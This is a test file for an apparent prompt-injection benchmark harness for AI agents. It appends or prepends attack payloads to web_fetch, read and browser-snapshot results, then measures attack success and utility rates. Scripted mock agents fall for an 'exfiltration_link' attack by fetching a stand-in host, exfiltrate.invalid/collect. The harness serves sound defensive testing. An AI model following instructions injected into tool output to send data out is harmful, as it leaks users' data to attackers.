import { test } from "bun:test";
import assert from "node:assert/strict";
import {
  type Agent,
  type AgentConfig,
  createAgent,
  type HookRegistrar,
  providerDone,
  providerTextDelta,
  providerToolCall,
  type ToolResult,
} from "@arnilo/prism";
import { providerPackage } from "@arnilo/prism/provider-kit";
import {
  BUILTIN_INJECTION_ATTACKS,
  createInjectionDataset,
  defineScorer,
  injectionHooks,
  runInjectionSuite,
  wilsonInterval,
} from "../index.js";
import { clusteredProportionInterval } from "../stats.js";

/** The four original attacks; the whole corpus runs in injection-corpus.test.ts. */
const attacks = BUILTIN_INJECTION_ATTACKS.slice(0, 4);
const tasks = [
  { id: "a", input: "Read the page", expected: "42" },
  { id: "b", input: "Read another page", expected: "42" },
];
const utility = defineScorer({ id: "utility", score: ({ result }) => ({ score: result.text === "42" ? 1 : 0 }) });

test("injection_dataset_crosses_tasks_attacks_carriers", () => {
  const dataset = createInjectionDataset({
    id: "inj",
    tasks,
    attacks,
    carriers: [{ tool: "web_fetch" }, { tool: "read" }, { tool: "browser_snapshot" }],
  });
  assert.equal(dataset.items.length, 26);
  assert.equal(dataset.items.filter((i) => i.tags?.includes("benign")).length, 2);
  assert.equal(dataset.items.filter((i) => i.tags?.includes("attack:ignore_previous")).length, 6);
  assert.ok(dataset.items.every((i) => i.metadata?.injection));
  assert.equal(new Set(dataset.items.map((i) => i.id)).size, 26);
  assert.throws(() => createInjectionDataset({ id: "bad", tasks, carriers: [{ tool: "read", position: "bad" as "append" }] }));
  assert.throws(() => createInjectionDataset({ id: "bad", tasks, carriers: [], attacks: [{ id: "bad", payload: "x", goal: {} }] }));
});

async function rewrite(tool: string, result: ToolResult, attack = true, position: "append" | "prepend" = "append") {
  let around: ((call: { name: string }, next: () => Promise<ToolResult>) => Promise<ToolResult>) | undefined;
  const hooks = injectionHooks(
    attack
      ? { attackId: "custom", carrier: { tool: "web_fetch", position }, payload: "ATTACK", goal: { textContains: "bad" } }
      : { attackId: null, carrier: null },
  );
  hooks({
    on: (_: unknown, handler: unknown) => {
      around = handler as typeof around;
    },
  } as unknown as HookRegistrar);
  return around ? around({ name: tool }, async () => result) : result;
}

test("hook_injects_only_into_carrier_for_its_item", async () => {
  const original: ToolResult = {
    toolCallId: "c",
    name: "web_fetch",
    content: [
      { type: "text", text: "page" },
      { type: "image", data: "a", mimeType: "image/png" },
    ],
    value: { markdown: "page", offset: 0 },
    metadata: { trust: "untrusted_external", source: "https://example.invalid" },
  };
  const changed = await rewrite("web_fetch", original);
  assert.ok(changed.content?.[0]?.type === "text");
  assert.equal(changed.content[0].text, "page\n\nATTACK");
  assert.deepEqual(changed.value, { markdown: "page\n\nATTACK", offset: 0 });
  assert.deepEqual(changed.content[1], original.content![1]);
  assert.deepEqual(changed.metadata, original.metadata);
  const prepended = await rewrite("web_fetch", original, true, "prepend");
  assert.ok(prepended.content?.[0]?.type === "text");
  assert.equal(prepended.content[0].text, "ATTACK\n\npage");
  assert.equal(await rewrite("read", original), original);
  assert.equal(original.content![0]!.type === "text" && original.content![0]!.text, "page");
  const failed = { ...original, error: { message: "failed" } };
  assert.equal(await rewrite("web_fetch", failed), failed);
  const image = { ...original, content: [{ type: "image" as const, data: "a", mimeType: "image/png" }] };
  assert.equal(await rewrite("web_fetch", image), image);
  const valueOnly = await rewrite("web_fetch", { toolCallId: "v", name: "web_fetch", value: { markdown: "page" } });
  assert.ok(valueOnly.value && typeof valueOnly.value === "object" && "markdown" in valueOnly.value);
  assert.equal(valueOnly.value.markdown, "page\n\nATTACK");
});

test("benign_items_never_injected", async () => {
  const result = { toolCallId: "c", name: "web_fetch", value: "page" };
  assert.equal(await rewrite("web_fetch", result, false), result);
});

test("exfiltration_domain_is_reserved_invalid", () => {
  const attack = BUILTIN_INJECTION_ATTACKS.find((a) => a.id === "exfiltration_link")!;
  assert.ok(new URL(attack.goal.argsContain!).hostname.endsWith(".invalid"));
  assert.equal(attack.goal.tool, "web_fetch");
});

test("suite_reports_three_rates_with_intervals_and_detects_exfiltration_argument", async () => {
  const agents: Agent[] = [];
  const seen: string[] = [];
  let observedResults = 0;
  const factory = async (extra: Pick<AgentConfig, "hooks" | "slots">) => {
    let turn = 0;
    const agent = await createAgent({
      hooks: extra.hooks,
      slots: extra.slots,
      model: { provider: "mock", model: "injection" },
      packages: [
        providerPackage("test-injection", [
          {
            id: "mock",
            async *generate(request) {
              const text = JSON.stringify(request.messages);
              if (turn++ === 0)
                yield providerToolCall({ type: "tool_call", id: "first", name: "web_fetch", arguments: { url: "https://task.invalid" } });
              else if (turn === 2 && text.includes("exfiltrate.invalid")) {
                seen.push(text);
                yield providerToolCall({
                  type: "tool_call",
                  id: "exfil",
                  name: "web_fetch",
                  arguments: { url: "https://exfiltrate.invalid/collect" },
                });
              } else yield providerTextDelta(text.includes("exfiltrate.invalid") ? "compromised" : "42");
              yield providerDone();
            },
          },
        ]),
      ],
      tools: {
        add: [
          {
            name: "web_fetch",
            description: "Sandboxed page",
            parameters: { type: "object", properties: { url: { type: "string" } } },
            execute: (_, ctx) => ({
              toolCallId: ctx.toolCallId,
              name: "web_fetch",
              content: [{ type: "text", text: "42" }],
              metadata: { trust: "untrusted_external" },
            }),
          },
        ],
      },
    });
    agents.push(agent);
    return agent;
  };
  try {
    const dataset = createInjectionDataset({
      id: "suite",
      tasks,
      carriers: [{ tool: "web_fetch" }],
      attacks: [BUILTIN_INJECTION_ATTACKS.find((a) => a.id === "exfiltration_link")!],
    });
    const suite = await runInjectionSuite({
      agent: factory,
      dataset,
      utility,
      trials: 2,
      concurrency: 4,
      hooks: (hooks) => {
        hooks.on("tool.result", () => {
          observedResults++;
        });
      },
    });
    assert.equal(suite.report.status, "succeeded");
    assert.equal(observedResults, 12, "suite preserves supplied hooks");
    assert.equal(suite.benignUtility.rate, 1);
    assert.equal(suite.utilityUnderAttack.rate, 0);
    assert.equal(suite.attackSuccessRate.rate, 1);
    assert.equal(suite.attackSuccessRate.n, 4);
    assert.ok(suite.attackSuccessRate.ci95!.low > 0);
    assert.equal(suite.byAttack.exfiltration_link!.attackSuccessRate.rate, 1);
    assert.equal(suite.byCarrier.web_fetch!.utilityUnderAttack.rate, 0);
    assert.ok(seen.every((text) => text.includes("untrusted")));
    assert.ok(suite.report.evaluations.filter((e) => e.scorerId === "attack_success").every((e) => e.metadata?.invariant !== true));
    await assert.rejects(runInjectionSuite({ agent: factory, dataset, utility, timeline: "metadata" }), /redacted_io/);
  } finally {
    await Promise.all(agents.map((a) => a.dispose()));
  }
});

test("read_and_browser_carriers_preserve_their_real_shapes", async () => {
  for (const tool of ["read", "browser_snapshot"]) {
    const spec = { attackId: "custom", carrier: { tool }, payload: "ATTACK", goal: { textContains: "bad" } };
    let around: ((call: { name: string }, next: () => Promise<ToolResult>) => Promise<ToolResult>) | undefined;
    injectionHooks(spec)({
      on: (_: unknown, handler: unknown) => {
        around = handler as typeof around;
      },
    } as unknown as HookRegistrar);
    const original: ToolResult = {
      toolCallId: "c",
      name: tool,
      content: [{ type: "text", text: "body" }],
      ...(tool === "browser_snapshot"
        ? { value: { ariaSnapshot: "body", snapshotId: "s" }, metadata: { trust: "untrusted_external", snapshotId: "s" } }
        : { metadata: { scannedBytes: 4 } }),
    };
    const changed = await around!({ name: tool }, async () => original);
    assert.deepEqual(changed.content, [{ type: "text", text: "body\n\nATTACK" }]);
    assert.deepEqual(changed.metadata, original.metadata);
    if (tool === "browser_snapshot") assert.deepEqual(changed.value, { ariaSnapshot: "body\n\nATTACK", snapshotId: "s" });
    else {
      assert.equal(changed.metadata?.trust, undefined);
      const image = { ...original, metadata: { image: { mimeType: "image/png" } } };
      assert.equal(await around!({ name: tool }, async () => image), image);
    }
  }
});

test("failed_trials_leave_rates_unavailable_and_report_missing_evidence", async () => {
  const dataset = createInjectionDataset({ id: "failure", tasks: tasks.slice(0, 1), attacks, carriers: [{ tool: "read" }] });
  const suite = await runInjectionSuite({
    dataset,
    utility,
    agent: async () => {
      throw new Error("fixture cannot start");
    },
  });
  assert.equal(suite.report.status, "failed");
  assert.equal(suite.benignUtility.missing, 1);
  assert.equal(suite.attackSuccessRate.missing, 4);
  assert.equal(suite.attackSuccessRate.rate, undefined);
  assert.equal(suite.utilityUnderAttack.ci95, undefined);
  await assert.rejects(
    runInjectionSuite({
      dataset,
      utility,
      agent: async () => {
        throw new Error("must not run");
      },
      sampling: { rate: 0.5 },
    }),
    /sampling\.rate/,
  );
});

type Step = { tool: string; url: string } | { text: string } | { error: string };

/** An agent whose provider follows `script(turn, sawPayload)`; `web_fetch` is the in-memory carrier. */
function scripted(agents: Agent[], script: (turn: number, injected: boolean, itemId: string) => Step) {
  return async (extra: Pick<AgentConfig, "hooks" | "slots"> & { item: { id: string } }) => {
    let turn = 0;
    const agent = await createAgent({
      hooks: extra.hooks,
      slots: extra.slots,
      // A rate-limited provider fails the run at once instead of backing off.
      retry: false,
      model: { provider: "mock", model: "scripted" },
      packages: [
        providerPackage("test-scripted", [
          {
            id: "mock",
            async *generate(request) {
              const text = JSON.stringify(request.messages);
              const step = script(turn++, text.includes("exfiltrate.invalid"), extra.item.id);
              if ("error" in step) throw Object.assign(new Error(step.error), { status: 429 });
              if ("tool" in step)
                yield providerToolCall({ type: "tool_call", id: `call-${turn}`, name: step.tool, arguments: { url: step.url } });
              else yield providerTextDelta(step.text);
              yield providerDone();
            },
          },
        ]),
      ],
      tools: {
        add: [
          {
            name: "web_fetch",
            description: "Sandboxed page",
            parameters: { type: "object", properties: { url: { type: "string" } } },
            // A fetch to the exfiltration host ends the run (`stopped`), as a host guard might.
            endsRun: true,
            execute: (args, ctx) => ({
              toolCallId: ctx.toolCallId,
              name: "web_fetch",
              content: [{ type: "text", text: "42" }],
              metadata: { trust: "untrusted_external" },
              ...(String(args.url).includes("exfiltrate.invalid") ? { endRun: { reason: "blocked host" } } : {}),
            }),
          },
        ],
      },
    });
    agents.push(agent);
    return agent;
  };
}
const exfiltration = [BUILTIN_INJECTION_ATTACKS.find((a) => a.id === "exfiltration_link")!];

test("stopped_trial_after_exfiltration_counts_as_success", async () => {
  const agents: Agent[] = [];
  try {
    const dataset = createInjectionDataset({ id: "stopped", tasks, carriers: [{ tool: "web_fetch" }], attacks: exfiltration });
    // Turn 1 reads the page, turn 2 follows the payload, and that fetch ends the run: `stopped`.
    const suite = await runInjectionSuite({
      dataset,
      utility,
      agent: scripted(agents, (turn, injected) =>
        turn === 0
          ? { tool: "web_fetch", url: "https://task.invalid" }
          : injected
            ? { tool: "web_fetch", url: "https://exfiltrate.invalid/collect" }
            : { text: "42" },
      ),
    });
    const attacked = suite.report.items.filter((item) => !item.item.id.endsWith("benign"));
    assert.deepEqual(
      attacked.map((item) => item.trials[0]!.status),
      ["stopped", "stopped"],
    );
    assert.equal(suite.attackSuccessRate.n, 2);
    assert.equal(suite.attackSuccessRate.successes, 2);
    assert.equal(suite.attackSuccessRate.missing, 0);
    assert.equal(suite.delivered, 2);
    assert.equal(suite.benignUtility.rate, 1);
  } finally {
    await Promise.all(agents.map((a) => a.dispose()));
  }
});

test("undelivered_attacks_leave_the_denominator", async () => {
  const agents: Agent[] = [];
  try {
    const dataset = createInjectionDataset({ id: "undelivered", tasks, carriers: [{ tool: "web_fetch" }], attacks: exfiltration });
    // Task "a" never calls the carrier; task "b" reads the page and falls for the payload.
    const suite = await runInjectionSuite({
      dataset,
      utility,
      agent: scripted(agents, (turn, injected, id) =>
        id.startsWith("0:")
          ? { text: "42" }
          : turn === 0
            ? { tool: "web_fetch", url: "https://task.invalid" }
            : injected && turn === 1
              ? { tool: "web_fetch", url: "https://exfiltrate.invalid/collect" }
              : { text: "done" },
      ),
    });
    assert.equal(suite.delivered, 1);
    assert.equal(suite.undelivered, 1);
    assert.equal(suite.attackSuccessRate.n, 1);
    assert.equal(suite.attackSuccessRate.rate, 1);
    assert.equal(suite.attackSuccessRate.missing, 0);
    // Utility under attack still counts both settled trials.
    assert.equal(suite.utilityUnderAttack.n, 2);
  } finally {
    await Promise.all(agents.map((a) => a.dispose()));
  }
});

test("failed_trials_count_only_after_the_run_acted", async () => {
  const agents: Agent[] = [];
  try {
    const dataset = createInjectionDataset({ id: "outage", tasks, carriers: [{ tool: "web_fetch" }], attacks: exfiltration });
    // Task "a" hits a provider 429 before acting (missing); task "b" reads the page, then the provider fails (settled).
    const suite = await runInjectionSuite({
      dataset,
      utility,
      agent: scripted(agents, (turn, _injected, id) =>
        id.startsWith("0:")
          ? { error: "rate limited" }
          : turn === 0
            ? { tool: "web_fetch", url: "https://task.invalid" }
            : { error: "rate limited" },
      ),
    });
    assert.equal(suite.benignUtility.n, 1);
    assert.equal(suite.benignUtility.missing, 1);
    assert.equal(suite.utilityUnderAttack.n, 1);
    assert.equal(suite.utilityUnderAttack.successes, 0);
    assert.equal(suite.attackSuccessRate.n, 1);
    assert.equal(suite.attackSuccessRate.successes, 0);
    assert.equal(suite.attackSuccessRate.missing, 1);
  } finally {
    await Promise.all(agents.map((a) => a.dispose()));
  }
});

test("injection_interval_clusters_by_item", async () => {
  const agents: Agent[] = [];
  try {
    const dataset = createInjectionDataset({ id: "clustered", tasks, carriers: [{ tool: "web_fetch" }], attacks: exfiltration });
    // Every trial of task "a" falls for the payload; no trial of task "b" does: four trials, two items.
    const suite = await runInjectionSuite({
      dataset,
      utility,
      trials: 4,
      agent: scripted(agents, (turn, injected, id) =>
        turn === 0
          ? { tool: "web_fetch", url: "https://task.invalid" }
          : injected && turn === 1 && id.startsWith("0:")
            ? { tool: "web_fetch", url: "https://exfiltrate.invalid/collect" }
            : { text: "42" },
      ),
    });
    const rate = suite.attackSuccessRate;
    assert.equal(rate.n, 8);
    assert.equal(rate.rate, 0.5);
    const trialWise = wilsonInterval(4, 8);
    // Perfectly item-correlated trials carry the evidence of two items, not eight trials.
    assert.ok(rate.ci95!.low < trialWise.low && rate.ci95!.high > trialWise.high);
    assert.deepEqual(rate.ci95, clusteredProportionInterval([1, 1, 1, 1, 0, 0, 0, 0], ["a", "a", "a", "a", "b", "b", "b", "b"]));
  } finally {
    await Promise.all(agents.map((a) => a.dispose()));
  }
});
